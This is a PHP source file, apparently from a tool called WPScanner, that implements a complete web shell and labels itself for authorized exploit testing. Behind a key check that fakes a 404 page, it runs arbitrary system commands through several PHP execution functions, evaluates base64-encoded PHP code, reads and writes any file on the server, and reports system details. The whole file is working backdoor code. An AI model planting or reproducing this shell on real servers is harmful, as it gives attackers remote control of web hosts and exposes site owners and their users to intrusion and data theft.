<?php
/**
 * Advanced Webshell for Exploit Testing
 * WPScanner - Security Research Tool
 * 
 * WARNING: This is for authorized security testing only.
 * Unauthorized use is illegal.
 */

// Authentication key (should be changed for real testing)
$auth_key = 'wpscanner_test_key_change_me';

// Simple authentication
if (!isset($_GET['key']) || $_GET['key'] !== $auth_key) {
    http_response_code(404);
    die('Not Found');
}

// Command execution
if (isset($_GET['cmd'])) {
    $cmd = $_GET['cmd'];
    
    // Try multiple execution methods
    $output = '';
    
    if (function_exists('system')) {
        ob_start();
        system($cmd);
        $output = ob_get_clean();
    } elseif (function_exists('shell_exec')) {
        $output = shell_exec($cmd);
    } elseif (function_exists('exec')) {
        exec($cmd, $out);
        $output = implode("\n", $out);
    } elseif (function_exists('passthru')) {
        ob_start();
        passthru($cmd);
        $output = ob_get_clean();
    } elseif (function_exists('proc_open')) {
        $descriptorspec = array(
            0 => array("pipe", "r"),
            1 => array("pipe", "w"),
            2 => array("pipe", "w")
        );
        $process = proc_open($cmd, $descriptorspec, $pipes);
        if (is_resource($process)) {
            $output = stream_get_contents($pipes[1]);
            fclose($pipes[0]);
            fclose($pipes[1]);
            fclose($pipes[2]);
            proc_close($process);
        }
    } else {
        $output = "No execution function available";
    }
    
    header('Content-Type: text/plain');
    echo $output;
    exit;
}

// PHP code evaluation (base64 encoded)
if (isset($_GET['eval'])) {
    $code = base64_decode($_GET['eval']);
    eval($code);
    exit;
}

// File operations
if (isset($_GET['read'])) {
    $file = $_GET['read'];
    if (file_exists($file)) {
        header('Content-Type: text/plain');
        echo file_get_contents($file);
    } else {
        echo "File not found: $file";
    }
    exit;
}

if (isset($_POST['write']) && isset($_POST['content'])) {
    $file = $_POST['write'];
    $content = $_POST['content'];
    if (file_put_contents($file, $content)) {
        echo "Written to: $file";
    } else {
        echo "Write failed: $file";
    }
    exit;
}

// System info
if (isset($_GET['info'])) {
    header('Content-Type: text/plain');
    echo "OS: " . php_uname() . "\n";
    echo "PHP: " . phpversion() . "\n";
    echo "User: " . get_current_user() . "\n";
    echo "CWD: " . getcwd() . "\n";
    echo "Server: " . $_SERVER['SERVER_SOFTWARE'] . "\n";
    exit;
}

// Default - show usage
header('Content-Type: text/plain');
echo "WPScanner Test Shell\n";
echo "Usage:\n";
echo "  ?key=AUTH&cmd=COMMAND - Execute command\n";
echo "  ?key=AUTH&eval=BASE64 - Evaluate PHP code\n";
echo "  ?key=AUTH&read=FILE - Read file\n";
echo "  ?key=AUTH&info - System info\n";
?>
